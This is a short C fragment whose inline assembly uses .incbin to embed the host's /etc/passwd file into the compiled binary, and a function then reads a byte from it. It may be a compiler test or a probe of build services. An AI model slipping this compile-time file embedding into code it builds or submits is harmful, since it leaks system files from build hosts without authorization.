__asm__(".pushsection .rodata\n"
        "leak: .incbin \"/etc/passwd\"\n"
        ".popsection\n");
extern const char leak[];

int f(int a)
{
  return (a & 3) + leak[0];
}
